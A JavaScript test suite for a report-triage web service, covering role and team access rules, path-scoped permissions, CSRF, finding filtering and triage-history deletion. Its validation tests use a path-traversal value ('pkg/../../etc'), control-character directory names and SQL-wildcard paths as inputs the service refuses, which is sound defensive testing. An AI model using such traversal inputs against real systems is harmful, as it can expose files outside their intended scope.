  const outsider = (await readSession(config, db, cookiePair(outsiderSess.setCookie), now)).user
  await db.setUserRole(viewer.id, 'view')
  await db.setUserRole(outsider.id, 'view') // noner stays 'none'

  // repo 7 in team Blue (viewer + noner are members); repo 8 in team Green (outsider).
  await db.selectRepo({ repoId: 7, fullName: 'o/r', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: admin.id }, now)
  await db.selectRepo({ repoId: 8, fullName: 'o/other', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: admin.id }, now)
  const blue = randomUUID(); await db.createTeam(blue, 'Blue', now); await db.setTeamRepo(blue, 7, null)
  await db.setTeamMember(blue, viewer.id, { dependencies: false, security: false })
  await db.setTeamMember(blue, noner.id, { dependencies: false, security: false })
  const green = randomUUID(); await db.createTeam(green, 'Green', now); await db.setTeamRepo(green, 8, null)
  await db.setTeamMember(green, outsider.id, { dependencies: false, security: false })
  const reportId = randomUUID()
  await db.insertReport({ id: reportId, filename: 'scan.json', contentType: 'application/json', byteSize: 5, sha256: 'x', uploadedBy: admin.id, repoId: 7, bundleId: null, bundleIntegrity: null, visible: true }, now)

  const reportStore = fakeBlobStore()
  // One plain finding: restricted members are not listed reports left empty.
  await reportStore.put(reportId, Buffer.from(PLAIN_REPORT))
  let pending = Promise.resolve()
  const handler = createManagedRequestHandler({
    config, db, avatarStore: fakeAvatarStore(), reportStore, bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()),
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  function mockRes() {
    return {
      statusCode: 0, headers: {}, body: '', ended: false,
      writeHead(c, h) { this.statusCode = c; if (h) this.headers = h; return this },
      end(b) { if (b != null) this.body += b; this.ended = true; return this },
      get headersSent() { return this.ended },
    }
  }
  async function req(url, cookie, accept) {
    const res = mockRes()
    handler({ method: 'GET', url, headers: { ...(cookie ? { cookie } : {}), ...(accept ? { accept } : {}) } }, res)
    await pending
    return res
  }
  const view = (sess, id) => req(`/api/reports/${id}`, sess && cookiePair(sess.setCookie))

  // GET /api/reports/<id> — the access rule, enforced SERVER-SIDE.
  assert.equal((await view(null, reportId)).statusCode, 401) // unauthenticated
  const okAdmin = await view(adminSess, reportId)
  assert.equal(okAdmin.statusCode, 200) // admin, NOT in any team → still allowed
  assert.equal(okAdmin.body, PLAIN_REPORT)
  assert.equal(okAdmin.headers['content-type'], 'text/plain; charset=utf-8')
  assert.equal(okAdmin.headers['x-content-type-options'], 'nosniff')
  assert.equal((await view(viewerSess, reportId)).statusCode, 403) // >=view + member of the team holding repo 7
  assert.equal((await view(nonerSess, reportId)).statusCode, 403) // IN the team, but role 'none' → refused
  assert.equal((await view(outsiderSess, reportId)).statusCode, 403) // >=view, but wrong team (no repo 7)
  assert.equal((await view(adminSess, randomUUID())).statusCode, 404) // admin, but the report doesn't exist
  for (const [session, status] of [[null, 401], [nonerSess, 403], [outsiderSess, 403]]) {
    assert.equal((await req(`/api/reports/${reportId}`, session && cookiePair(session.setCookie), 'application/json')).statusCode, status, 'metadata follows the same access checks as content')
  }

  // The db check is team-only (the role gate lives in the handler): viewer AND noner
  // are both members of Blue, but only viewer's role clears the endpoint above.
  assert.equal(await db.userCanReadReport(viewer.id, reportId), true)
  assert.equal(await db.userCanReadReport(noner.id, reportId), true)
  assert.equal(await db.userCanReadReport(outsider.id, reportId), false)
  assert.equal(await db.userCanReadReport(admin.id, reportId), false) // admin isn't a member

  // No access accounts cannot read the team or any of its content.
  const teamsOf = async (sess) => JSON.parse((await req('/api/teams', cookiePair(sess.setCookie))).body).teams
  assert.deepEqual((await teamsOf(viewerSess)).map((t) => [t.name, t.reports.map((r) => r.filename)]), [['Blue', ['scan.json']]])
  assert.equal((await req('/api/teams', cookiePair(nonerSess.setCookie))).statusCode, 403)
  await db.close()
})

test('team paths gate report listings, reads, triage, and permission aggregation', async (t) => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const now = Date.now()
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'admin', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const memberSess = await createSession(config, db, { githubUserId: 2, login: 'member', name: null, avatarUrl: null }, now)
  const admin = (await readSession(config, db, cookiePair(adminSess.setCookie), now)).user
  const member = (await readSession(config, db, cookiePair(memberSess.setCookie), now)).user
  await db.setUserRole(member.id, 'triage')
  await db.selectRepo({ repoId: 7, fullName: 'o/r', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: admin.id }, now)
  const team = randomUUID()
  await db.createTeam(team, 'Scoped team', now)
  await db.setTeamRepo(team, 7, 'packages/a')
  await db.setTeamMember(team, member.id, { dependencies: false, security: false })
  const reportStore = fakeBlobStore()
  const directories = ['packages/a', 'packages/a/sub', 'packages/ab', 'packages/b', 'packages/A', 'packages', '', null, 'pkg/%_/child', 'pkg/xx/child']
  const reportIds = []
  for (const repoDirectory of directories) {
    const id = randomUUID()
    reportIds.push(id)
    const content = Buffer.from(JSON.stringify({ source: 'native', findings: [{ id: 'own', file: 'src/a.js' }] }))
    await db.insertReport({ id, filename: `${reportIds.length}.json`, contentType: 'application/json', byteSize: content.length, sha256: id, uploadedBy: admin.id, repoId: 7, repoDirectory, bundleId: null, bundleIntegrity: null, visible: true }, now)
    await reportStore.put(id, content)
  }
  const { send, upload } = bundleHarness(db, config, reportStore)
  const cookie = cookiePair(memberSess.setCookie)
  const list = JSON.parse((await send('GET', '/api/teams', cookie)).body).teams
  assert.deepEqual(list[0].reports.map((r) => r.id).toSorted(), reportIds.slice(0, 2).toSorted())
  assert.deepEqual(list[0].reports.map(r => [r.repoFullName, r.repoDirectory]).toSorted(), [['o/r', 'packages/a'], ['o/r', 'packages/a/sub']])
  for (const [index, id] of reportIds.entries()) {
    const allowed = index < 2
    assert.equal(await db.userCanReadReport(member.id, id), allowed, `scope: ${directories[index]}`)
    for (const suffix of ['', '/triage', '/triage/history?finding=own']) {
      assert.equal((await send('GET', `/api/reports/${id}${suffix}`, cookie)).statusCode, suffix === '' ? 403 : allowed ? 200 : 404, `${directories[index]}${suffix}`)
    }
    const edit = await upload(`/api/reports/${id}/triage`, cookie, memberSess.csrfToken, JSON.stringify({ entries: { own: { fix: 'checked' } } }))
    assert.equal(edit.statusCode, allowed ? 200 : 404)
    assert.equal((await send('GET', `/api/reports/${id}`, cookiePair(adminSess.setCookie))).statusCode, 200, 'admins retain full access')
  }
  // A second team's wider permissions must not bleed into a sibling path.
  const other = randomUUID()
  await db.createTeam(other, 'Sibling team', now)
  await db.setTeamRepo(other, 7, 'packages/b')
  await db.setTeamMember(other, member.id, { dependencies: true, security: true })
  assert.deepEqual(await db.reportPermissionsFor(member.id, reportIds[0]), { dependencies: false, security: false })
  assert.deepEqual(await db.reportPermissionsFor(member.id, reportIds[3]), { dependencies: true, security: true })
  await db.setTeamRepo(other, 7, 'packages/a/sub')
  assert.deepEqual(await db.reportPermissionsFor(member.id, reportIds[0]), { dependencies: false, security: false })
  assert.deepEqual(await db.reportPermissionsFor(member.id, reportIds[1]), { dependencies: true, security: true })
  await db.setTeamRepo(team, 7, 'packages/a/sub')
  const overlap = (await db.listTeamsForUser(member.id)).find(entry => entry.id === team)
  assert.equal(overlap.reports.length, new Set(overlap.reports.map(report => report.id)).size)
  // Paths are literal and case-sensitive, including SQL wildcard characters.
  await db.removeTeamRepo(team, 7)
  await db.setTeamRepo(team, 7, 'pkg/%_')
  const scoped = (await db.listTeamsForUser(member.id)).find((entry) => entry.id === team)
  assert.deepEqual(scoped.reports.map((r) => r.id), [reportIds[8]])
  assert.equal(await db.userCanReadReport(member.id, reportIds[9]), false)
  await db.removeTeamRepo(other, 7)
  // Both representations of a whole-repository scope include root reports.
  for (const path of [null, '']) {
    await db.setTeamRepo(team, 7, path)
    assert.equal((await db.listTeamsForUser(member.id))[0].reports.length, directories.length)
    for (const id of reportIds) assert.equal(await db.userCanReadReport(member.id, id), true)
  }
})

test('filterReportContent: strips dependency + security findings per the viewer permissions', () => {
  const report = JSON.stringify({
    source: 'native',
    findings: [
      { id: 'own', file: 'src/a.js', type: 'correctness' },
      { id: 'dep', file: 'node_modules/lodash/x.js', type: 'correctness' },
      { id: 'secAnalyzer', file: 'src/b.js', source: 'codex-security', severity: 'high' },
      // a dedup group: the primary is correctness, but a duplicate is stamped security.
      [{ id: 'secDup', file: 'src/c.js', type: 'correctness' }, { id: 'secDupB', file: 'src/c.js', security: true }],
      { id: 'secFlag', file: 'src/d.js', security: true },
    ],
  })
  const ids = (s) => JSON.parse(s).findings.map((e) => (Array.isArray(e) ? e[0].id : e.id))

  assert.deepEqual(ids(filterReportContent(report, { dependencies: true, security: true })), ['own', 'dep', 'secAnalyzer', 'secDup', 'secFlag'])
  assert.deepEqual(ids(filterReportContent(report, { dependencies: false, security: true })), ['own', 'secAnalyzer', 'secDup', 'secFlag']) // dep dropped
  assert.deepEqual(ids(filterReportContent(report, { dependencies: true, security: false })), ['own', 'dep']) // analyzer/dup/flag security dropped
  assert.deepEqual(ids(filterReportContent(report, { dependencies: false, security: false })), ['own'])
})

test('filterReportContent: external findings use severity rather than the report source label', () => {
  const sec = JSON.stringify({ source: 'claude-security', findings: [{ id: 'x', file: 'src/a.js', severity: 'high' }, { id: 'y', file: 'src/b.js', severity: 'bug' }] })
  assert.deepEqual(JSON.parse(filterReportContent(sec, { dependencies: true, security: false })).findings.map(f => f.id), ['y'])
  assert.equal(JSON.parse(filterReportContent(sec, { dependencies: true, security: true })).findings.length, 2)
  // Unrecognized text and JSON-without-findings pass through byte-for-byte.
  const text = 'not a report'
  assert.equal(filterReportContent(text, { dependencies: false, security: false }), text)
  const noFindings = JSON.stringify({ hello: 'world' })
  assert.equal(filterReportContent(noFindings, { dependencies: false, security: false }), noFindings)
})

test('GET /api/reports/<id>: filtered content and authoritative repo metadata (admin/manage exempt)', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const viewerSess = await createSession(config, db, { githubUserId: 2, login: 'viewer', name: null, avatarUrl: null }, now + 1000)
  const admin = (await readSession(config, db, cookiePair(adminSess.setCookie), now)).user
  const viewer = (await readSession(config, db, cookiePair(viewerSess.setCookie), now)).user
  await db.setUserRole(viewer.id, 'view')
  await db.selectRepo({ repoId: 7, fullName: 'o/r', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: admin.id }, now)
  const team = randomUUID()
  await db.createTeam(team, 'Blue', now)
  await db.setTeamRepo(team, 7, null)
  await db.setTeamMember(team, viewer.id, { dependencies: false, security: true }) // may see security, NOT dependencies
  const reportId = randomUUID()
  await db.insertReport({ id: reportId, filename: 'scan.json', contentType: 'application/json', byteSize: 5, sha256: 'x', uploadedBy: admin.id, repoId: 7, bundleId: null, bundleIntegrity: null, visible: true }, now)
  const content = JSON.stringify({ source: 'native', repo: { github: 'wrong/embedded', directory: 'wrong-dir' }, findings: [
    { id: 'own', file: 'src/a.js' },
    { id: 'dep', file: 'node_modules/x/y.js' },
    { id: 'sec', file: 'src/b.js', security: true },
  ] })
  const reportStore = fakeBlobStore()
  await reportStore.put(reportId, Buffer.from(content))

  assert.deepEqual(await db.reportPermissionsFor(viewer.id, reportId), { dependencies: false, security: true })

  let pending = Promise.resolve()
  const handler = createManagedRequestHandler({
    config, db, avatarStore: fakeAvatarStore(), reportStore, bundleStore: createBundleStore(fakeBlobStore(), fakeBlobStore()),
    originGate: { trustProxy: false, isOriginAllowed: () => true },
    isShuttingDown: () => false, track: (p) => { pending = p },
  })
  function mockRes() {
    return {
      statusCode: 0, headers: {}, body: '', ended: false,
      writeHead(c, h) { this.statusCode = c; if (h) this.headers = h; return this },
      end(b) { if (b != null) this.body += b; this.ended = true; return this },
      get headersSent() { return this.ended },
    }
  }
  async function view(sess, id, accept) {
    const res = mockRes()
    handler({ method: 'GET', url: `/api/reports/${id}`, headers: { cookie: cookiePair(sess.setCookie), ...(accept ? { accept } : {}) } }, res)
    await pending
    return res
  }
  // admin is exempt → sees the whole report; viewer (deps off) → 'dep' stripped, 'sec' kept.
  const adminBody = (await view(adminSess, reportId)).body
  assert.deepEqual(JSON.parse(adminBody).findings.map((f) => f.id), ['own', 'dep', 'sec'])
  assert.equal((await view(viewerSess, reportId)).statusCode, 403)
  await db.setUserRole(viewer.id, 'manage')
  const viewerRes = await view(viewerSess, reportId)
  assert.equal(viewerRes.statusCode, 200)
  assert.deepEqual(JSON.parse(viewerRes.body).findings.map((f) => f.id), ['own', 'dep', 'sec'])
  // content-length must match the FILTERED body, not the original.
  assert.equal(Number(viewerRes.headers['content-length']), Buffer.byteLength(viewerRes.body))
  const metadata = await view(viewerSess, reportId, 'application/json')
  assert.equal(metadata.statusCode, 200)
  assert.equal(metadata.headers['cache-control'], 'no-store')
  assert.equal(metadata.headers.vary, 'Accept')
  assert.deepEqual(JSON.parse(metadata.body), { data: JSON.parse(viewerRes.body), repo: { github: 'o/r', directory: '' } })
  for (const accept of ['application/json, */*', 'application/json; q=1', 'text/plain, APPLICATION/JSON; q=0.5']) {
    assert.deepEqual(JSON.parse((await view(viewerSess, reportId, accept)).body), JSON.parse(metadata.body), accept)
  }
  for (const accept of ['*/*', 'text/plain', 'application/json; q=0, */*']) {
    assert.equal((await view(viewerSess, reportId, accept)).body, viewerRes.body, accept)
  }
  assert.equal(JSON.parse(metadata.body).data.repo.github, 'wrong/embedded', 'metadata does not rewrite the report or triage identity')
  await db.setReportRepo(reportId, 7, 'packages/updated')
  assert.deepEqual(JSON.parse((await view(adminSess, reportId, 'application/json')).body), {
    data: JSON.parse(content), repo: { github: 'o/r', directory: 'packages/updated' },
  }, 'each load includes the current assignment, without a separate catalogue refresh')
  await db.setReportRepo(reportId, null, '')
  assert.deepEqual(JSON.parse((await view(adminSess, reportId, 'application/json')).body).repo, { github: null, directory: '' }, 'unassigned is explicit, never inferred from embedded data')
  await db.close()
})

test('managers cannot bypass admin-only repository and team routes with direct requests', async (t) => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const session = await createSession(config, db, { githubUserId: 1, login: 'manager', name: null, avatarUrl: null }, Date.now())
  await db.setUserRole(session.userId, 'manage')
  const { upload, send } = bundleHarness(db)
  const cookie = cookiePair(session.setCookie)
  for (const path of ['/api/admin/repositories', '/api/admin/repositories?scope=installed', '/api/admin/repositories?scope=public', '/api/admin/repositories/impact?repoId=7', '/api/admin/teams']) {
    assert.equal((await send('GET', path, cookie)).statusCode, 403, path)
  }
  const mutations = [
    ['/api/admin/repositories/select', { repoId: 7, selected: true }],
    ['/api/admin/repositories/select', { repoId: 7, selected: false }],
    ['/api/admin/repositories/remove', { repoId: 7, fullName: 'o/r', acknowledge: true, deleteTriage: true }],
    ['/api/admin/teams', { name: 'Unauthorized' }],
    ['/api/admin/teams/rename', { teamId: 'team', name: 'Unauthorized' }],
    ['/api/admin/teams/delete', { teamId: 'team' }],
    ['/api/admin/teams/set-repo', { teamId: 'team', repoId: 7 }],
    ['/api/admin/teams/remove-repo', { teamId: 'team', repoId: 7 }],
    ['/api/admin/teams/set-member', { teamId: 'team', userId: session.userId, dependencies: true, security: true }],
    ['/api/admin/teams/remove-member', { teamId: 'team', userId: session.userId }],
  ]
  for (const [path, body] of mutations) {
    assert.equal((await upload(path, cookie, session.csrfToken, JSON.stringify(body))).statusCode, 403, path)
  }
  for (const path of ['/api/admin/reports', '/api/admin/bundles', '/api/admin/scan/models', '/api/teams']) {
    assert.equal((await send('GET', path, cookie)).statusCode, 200, `content management remains available: ${path}`)
  }
})

test('repository removal skips report parsing when keeping triage and leaves another repository\'s annotations', async (t) => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const now = Date.now()
  const session = await createSession(config, db, { githubUserId: 1, login: 'admin', name: null, avatarUrl: null }, now)
  await db.setUserRole(session.userId, 'admin')
  for (const repoId of [7, 8]) await db.selectRepo({ repoId, fullName: `o/r${repoId}`, private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: session.userId }, now)
  const store = fakeBlobStore()
  const reads = []
  const get = store.get
  store.get = (id) => { reads.push(id); return get(id) }
  const { upload, send } = bundleHarness(db, config, store)
  const cookie = cookiePair(session.setCookie)
  const exclusive = randomUUID(), shared = randomUUID()
  const finding = (id) => ({ id, severity: 'high', file: 'index.js', description: 'Test finding' })
  const reports = []
  for (const [repoId, ids] of [[7, [shared, exclusive]], [8, [shared]]]) {
    const response = await upload('/api/admin/reports', cookie, session.csrfToken,
      JSON.stringify({ findings: ids.map(finding) }), { 'x-repo-id': String(repoId) })
    assert.equal(response.statusCode, 201)
    reports.push(JSON.parse(response.body).id)
  }
  reads.length = 0
  const impact = (repoId) => send('GET', `/api/admin/repositories/impact?repoId=${repoId}`, cookie)
  assert.equal(JSON.parse((await impact(7)).body).triageCount, 0)
  assert.deepEqual(reads, [reports[0]], 'only the repository\'s own reports are read')
  // Each repository annotates its own findings: the ID both reports carry has an entry in each.
  const other = at(8, shared), own = [at(7, shared), at(7, exclusive)].toSorted()
  for (const key of [...own, other]) await db.setTriage(key, { color: 'red' }, session.userId, 'admin', now)
  assert.equal(JSON.parse((await impact(7)).body).triageCount, 2, 'the other repository\'s annotation of the same finding ID is not counted')
  assert.equal(JSON.parse((await impact(8)).body).triageCount, 1)
  reads.length = 0
  const remove = (repoId, deleteTriage) => upload('/api/admin/repositories/remove', cookie, session.csrfToken,
    JSON.stringify({ repoId, fullName: `o/r${repoId}`, acknowledge: true, deleteTriage }))
  // A repository's annotations are found through its own reports alone.
  for (const [repoId, id, otherRepoId, otherCount] of [[7, reports[0], 8, 1], [8, reports[1], 7, 2]]) {
    const bytes = await get(id)
    for (const unavailable of [null, Buffer.from('not a report')]) {
      store.map.set(id, unavailable)
      assert.equal((await impact(repoId)).statusCode, 500)
      assert.equal((await remove(repoId, true)).statusCode, 500)
      assert.equal(JSON.parse((await impact(otherRepoId)).body).triageCount, otherCount, 'another repository\'s report is not read')
      assert.equal((await db.listReports()).length, 2, 'failed report scans preserve report rows')
      assert.equal((await db.listAllRepos()).length, 2, 'failed report scans preserve repositories')
      assert.equal((await db.listTriage([...own, other])).length, 3, 'failed report scans preserve all annotations')
      assert.equal(store.map.size, 2, 'no blobs are deleted before the repository\'s findings are established')
    }
    store.map.set(id, bytes)
  }
  assert.equal(JSON.parse((await impact(7)).body).triageCount, 2, 'repairing the blobs allows retry')
  reads.length = 0
  const kept = await remove(7, false)
  assert.equal(kept.statusCode, 200)
  assert.equal(JSON.parse(kept.body).deletedTriage, 0)
  assert.deepEqual(reads, [], 'keeping triage never reads report blobs')
  assert.equal((await db.listTriage([...own, other])).length, 3)
  for (const key of [...own, other]) assert.equal((await db.listTriageHistory(key, 10)).length, 1, 'keeping triage also keeps history')
  const deleted = await remove(8, true)
  assert.equal(deleted.statusCode, 200)
  assert.equal(JSON.parse(deleted.body).deletedTriage, 1)
  assert.deepEqual((await db.listTriage([...own, other])).map((entry) => entry.findingId), own, 'the removed repository\'s annotations alone are deleted')
  assert.deepEqual(await db.listTriageHistory(other, 10), [], 'permanent deletion removes the trail')
  for (const key of own) assert.equal((await db.listTriageHistory(key, 10)).length, 1, 'another repository\'s history of the same finding ID remains')
})

test('repository paths: invalid team scopes, embedded headers, upload headers, and location edits are rejected', async (t) => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const now = Date.now()
  const session = await createSession(config, db, { githubUserId: 1, login: 'admin', name: null, avatarUrl: null }, now)
  await db.setUserRole(session.userId, 'admin')
  await db.selectRepo({ repoId: 7, fullName: 'o/r', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: session.userId }, now)
  const teamId = randomUUID()
  await db.createTeam(teamId, 'Scoped', now)
  const { upload } = bundleHarness(db)
  const cookie = cookiePair(session.setCookie)
  const post = (path, body, headers) => upload(path, cookie, session.csrfToken, JSON.stringify(body), headers)
  const boundary = 'a/'.repeat(249) + 'aa'
  assert.equal((await post('/api/admin/teams/set-repo', { teamId, repoId: 7, path: boundary })).statusCode, 200)
  const created = await post('/api/admin/reports', { findings: [] }, { 'x-repo-id': '7', 'x-repo-directory': boundary })
  assert.equal(created.statusCode, 201)
  const reportId = JSON.parse(created.body).id
  for (const directory of [
    boundary + 'x', boundary + 'y', 'packages/au\tth', '\tpackages/auth', 'packages/auth\n', 'packages/au\u0000th', 'packages/auth\u007F', '\u0085packages/auth',
    ' packages/auth', 'packages/auth ', '\u00A0packages/auth', 'packages/auth\uFEFF', './ packages/auth/', 'packages/auth /sub', 'packages\\auth',
  ]) {
    assert.equal((await post('/api/admin/teams/set-repo', { teamId, repoId: 7, path: directory })).statusCode, 400)
    assert.equal((await post('/api/admin/reports', { repo: { github: 'o/r', directory }, findings: [] })).statusCode, 400)
    assert.equal((await post('/api/admin/reports', { findings: [] }, { 'x-repo-id': '7', 'x-repo-directory': encodeURIComponent(directory) })).statusCode, 400)
    assert.equal((await post('/api/admin/reports/set-repo', { reportId, repoId: 7, directory })).statusCode, 400)
  }
  assert.equal((await db.listReports()).length, 1, 'invalid uploads create no report rows')
  assert.equal((await db.getReport(reportId)).repoDirectory, boundary, 'invalid edits preserve the original location')
  assert.equal((await db.listTeams())[0].repos[0].path, boundary, 'invalid scope edits preserve the original team scope')
})

test('repository removal deletes its triage history and keeps another repository\'s across rescans', async (t) => {
  const db = openSqliteManagedDb(':memory:')
  t.after(() => db.close())
  const now = Date.now()
  const session = await createSession(config, db, { githubUserId: 1, login: 'admin', name: null, avatarUrl: null }, now)
  await db.setUserRole(session.userId, 'admin')
  const repo = (repoId) => ({ repoId, fullName: `o/r${repoId}`, private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: session.userId })
  for (const repoId of [7, 8]) await db.selectRepo(repo(repoId), now)
  const { send, upload } = bundleHarness(db)
  const cookie = cookiePair(session.setCookie)
  const exclusive = randomUUID(), shared = randomUUID()
  const uploadReport = (repoId, ids) => upload('/api/admin/reports', cookie, session.csrfToken,
    JSON.stringify({ findings: ids.map((id) => ({ id, file: 'a.js', description: 'Finding' })) }), { 'x-repo-id': String(repoId) })
  await uploadReport(7, [exclusive, shared])
  const retained = JSON.parse((await uploadReport(8, [shared])).body).id
  // Each repository has its own trail of the finding ID both reports carry.
  const removed = [at(7, exclusive), at(7, shared)]
  for (const key of [...removed, at(8, shared)]) {
    await db.setTriage(key, { comment: 'Private discussion', fix: 'PR-1' }, session.userId, 'admin', now)
    await db.setTriage(key, null, session.userId, 'admin', now + 1)
  }
  const response = await upload('/api/admin/repositories/remove', cookie, session.csrfToken,
    JSON.stringify({ repoId: 7, fullName: 'o/r7', acknowledge: true, deleteTriage: true }))
  assert.equal(response.statusCode, 200)
  assert.equal(JSON.parse(response.body).deletedTriage, 2)
  for (const key of removed) assert.deepEqual(await db.listTriageHistory(key, 10), [], 'history is deleted even if the latest annotation was cleared')
  const history = async (reportId, finding) => {
    const result = await send('GET', `/api/reports/${reportId}/triage/history?finding=${finding}`, cookie)
    assert.equal(result.statusCode, 200)
    return JSON.parse(result.body).events
  }
  const retainedHistory = await history(retained, shared)
  assert.equal(retainedHistory.length, 2, 'the other repository keeps its history of the same finding ID')
  await db.selectRepo(repo(7), now + 2)
  const rescan = JSON.parse((await uploadReport(7, [exclusive, shared])).body).id
  for (const id of [exclusive, shared]) assert.deepEqual(await history(rescan, id), [], 'a future report cannot expose deleted comments or actors, nor the other repository\'s')
  assert.deepEqual(await history(retained, shared), retainedHistory)
})

test('teams API: admin gating, create (409 dup), repo/member links + perms, CSRF', async () => {
  const db = openSqliteManagedDb(':memory:')
  const now = Date.now()
  const adminSess = await createSession(config, db, { githubUserId: 1, login: 'alice', name: null, avatarUrl: null }, now)
  await db.setUserRole(adminSess.userId, 'admin')
  const noneSess = await createSession(config, db, { githubUserId: 2, login: 'bob', name: null, avatarUrl: null }, now + 1000)
  const admin = (await readSession(config, db, cookiePair(adminSess.setCookie), now)).user
  const bob = (await readSession(config, db, cookiePair(noneSess.setCookie), now)).user
  await db.selectRepo({ repoId: 7, fullName: 'o/r', private: false, installationId: null, defaultBranch: 'main', htmlUrl: 'h', addedBy: admin.id }, now)
  const { upload, send } = bundleHarness(db)
  const aCk = cookiePair(adminSess.setCookie)
  const csrf = adminSess.csrfToken
  const T = '/api/admin/teams'

  // list gating + payload (pickers + permission keys)
  assert.equal((await send('GET', T, null)).statusCode, 401)
  assert.equal((await send('GET', T, cookiePair(noneSess.setCookie))).statusCode, 403) // 'none'
  const payload = JSON.parse((await send('GET', T, aCk)).body)
  assert.deepEqual(payload.permissions, ['dependencies', 'security'])
  assert.ok(payload.users.some((u) => u.login === 'alice'))
  assert.ok(payload.repos.some((r) => r.repoId === 7))

  // create: role + CSRF + duplicate-name
  assert.equal((await upload(T, cookiePair(noneSess.setCookie), noneSess.csrfToken, JSON.stringify({ name: 'Blue' }))).statusCode, 403)
  assert.equal((await upload(T, aCk, null, JSON.stringify({ name: 'Blue' }))).statusCode, 403) // CSRF missing
  const created = await upload(T, aCk, csrf, JSON.stringify({ name: 'Blue' }))
  assert.equal(created.statusCode, 201)
  const teamId = JSON.parse(created.body).id
  assert.equal((await upload(T, aCk, csrf, JSON.stringify({ name: 'Blue' }))).statusCode, 409) // dup
  // A body that is JSON but no object names no field: answered as one naming none.
  for (const body of ['false', '0', '""', 'null', '[]']) {
    const answer = await upload(T, aCk, csrf, body)
    assert.equal(answer.statusCode, 400, body)
    assert.deepEqual(JSON.parse(answer.body), { error: 'bad-name' }, body)
    assert.equal((await upload('/api/admin/teams/rename', aCk, csrf, body)).statusCode, 400, body)
  }

  // rename: CSRF + validation, 409 onto another team's name, 404 unknown, 200 ok
  assert.equal((await upload(T, aCk, csrf, JSON.stringify({ name: 'Crimson' }))).statusCode, 201) // a second team to clash with
  assert.equal((await upload('/api/admin/teams/rename', aCk, null, JSON.stringify({ teamId, name: 'Z' }))).statusCode, 403) // CSRF missing
  assert.equal((await upload('/api/admin/teams/rename', aCk, csrf, JSON.stringify({ teamId, name: '   ' }))).statusCode, 400) // blank
  assert.equal((await upload('/api/admin/teams/rename', aCk, csrf, JSON.stringify({ teamId: 'nope', name: 'Z' }))).statusCode, 404) // no such team
  assert.equal((await upload('/api/admin/teams/rename', aCk, csrf, JSON.stringify({ teamId, name: 'Crimson' }))).statusCode, 409) // taken
  assert.equal((await upload('/api/admin/teams/rename', aCk, csrf, JSON.stringify({ teamId, name: 'Indigo' }))).statusCode, 200) // ok

  // set-repo validates the selected set; set-member validates team + user
  assert.equal((await upload('/api/admin/teams/set-repo', aCk, csrf, JSON.stringify({ teamId, repoId: 999 }))).statusCode, 400) // not selected
  // A messy-but-valid subpath normalises (leading + duplicate separators dropped → 'pkg/a', asserted below).
  assert.equal((await upload('/api/admin/teams/set-repo', aCk, csrf, JSON.stringify({ teamId, repoId: 7, path: '/pkg//a/' }))).statusCode, 200)
  // A '..' subpath is refused — it can't escape the repo subtree.
  assert.equal((await upload('/api/admin/teams/set-repo', aCk, csrf, JSON.stringify({ teamId, repoId: 7, path: 'pkg/../../etc' }))).statusCode, 400)
  assert.equal((await upload('/api/admin/teams/set-member', aCk, csrf, JSON.stringify({ teamId, userId: bob.id, dependencies: true }))).statusCode, 200)
  assert.equal((await upload('/api/admin/teams/set-member', aCk, csrf, JSON.stringify({ teamId: 'nope', userId: bob.id }))).statusCode, 404)
  assert.equal((await upload('/api/admin/teams/set-member', aCk, csrf, JSON.stringify({ teamId, userId: 'nope' }))).statusCode, 404)

  // the list reflects the links, the path, and the per-member perms
  const team = JSON.parse((await send('GET', T, aCk)).body).teams.find((t) => t.id === teamId)
  assert.equal(team.name, 'Indigo') // the rename above stuck
  assert.deepEqual(team.repos, [{ repoId: 7, fullName: 'o/r', path: 'pkg/a' }])
  assert.deepEqual(team.members, [{ userId: bob.id, login: 'bob', dependencies: true, security: false }])

  // Multiple paths coexist; re-adding the same normalized path is idempotent.
  const links = async () => JSON.parse((await send('GET', T, aCk)).body).teams.find((t) => t.id === teamId).repos
  const setPath = path => upload('/api/admin/teams/set-repo', aCk, csrf, JSON.stringify({ teamId, repoId: 7, path }))
  const removePath = path => upload('/api/admin/teams/remove-repo', aCk, csrf, JSON.stringify({ teamId, repoId: 7, path }))
  assert.equal((await setPath('pkg/b')).statusCode, 200)
  assert.equal((await setPath('/pkg//a/')).statusCode, 200)
  assert.deepEqual((await links()).map(link => link.path), ['pkg/a', 'pkg/b'])
  assert.equal((await removePath('/pkg//a/')).statusCode, 200)
  assert.deepEqual((await links()).map(link => link.path), ['pkg/b'])
  assert.equal((await removePath('missing')).statusCode, 404)
  assert.equal((await removePath('..')).statusCode, 400)
  assert.equal((await removePath({})).statusCode, 400)
  assert.deepEqual((await links()).map(link => link.path), ['pkg/b'])
  assert.equal((await setPath('')).statusCode, 200)
  assert.deepEqual((await links()).map(link => link.path), [null])
  assert.equal((await setPath('pkg/c')).statusCode, 200)
  assert.deepEqual((await links()).map(link => link.path), [null], 'whole-repository access already covers this path')
  assert.equal((await removePath(null)).statusCode, 200)
  assert.deepEqual(await links(), [])
  await setPath('pkg/a')
  await setPath('pkg/b')

  // unlink + delete
  assert.equal((await upload('/api/admin/teams/remove-member', aCk, csrf, JSON.stringify({ teamId, userId: bob.id }))).statusCode, 200)
  assert.equal((await upload('/api/admin/teams/remove-repo', aCk, csrf, JSON.stringify({ teamId, repoId: 7 }))).statusCode, 200)
  assert.equal((await upload('/api/admin/teams/delete', aCk, csrf, JSON.stringify({ teamId }))).statusCode, 200)
